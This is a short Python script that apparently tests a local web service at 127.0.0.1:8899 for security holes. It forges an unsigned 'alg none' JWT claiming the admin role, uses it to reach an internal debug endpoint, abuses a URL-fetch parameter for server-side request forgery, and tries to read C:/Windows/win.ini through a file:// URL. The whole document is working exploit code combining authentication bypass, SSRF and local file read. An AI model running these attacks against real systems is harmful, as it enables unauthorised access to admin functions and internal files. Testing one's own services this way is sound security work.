import base64, json, urllib.request

O = urllib.request.build_opener(urllib.request.ProxyHandler({}))

def b64(d):
    return base64.urlsafe_b64encode(json.dumps(d, separators=(',', ':')).encode()).rstrip(b'=').decode()

TOK = b64({"alg": "none", "typ": "JWT"}) + "." + b64({"sub": "admin", "role": "admin"}) + "."

def get(url, tok=True):
    h = {"Authorization": "Bearer " + TOK} if tok else {}
    try:
        with O.open(urllib.request.Request(url, headers=h), timeout=8) as r:
            return r.status, r.read().decode('utf-8', 'replace')[:300]
    except Exception as e:
        return 'ERR', str(e)[:200]

print("root:", get("http://127.0.0.1:8899/", False))
print("debug direct:", get("http://127.0.0.1:8899/api/internal/debug"))
print("via fetch:", get("http://127.0.0.1:8899/api/fetch?url=http://127.0.0.1:8899/api/internal/debug"))
print("file:", get("http://127.0.0.1:8899/api/fetch?url=file:///C:/Windows/win.ini"))
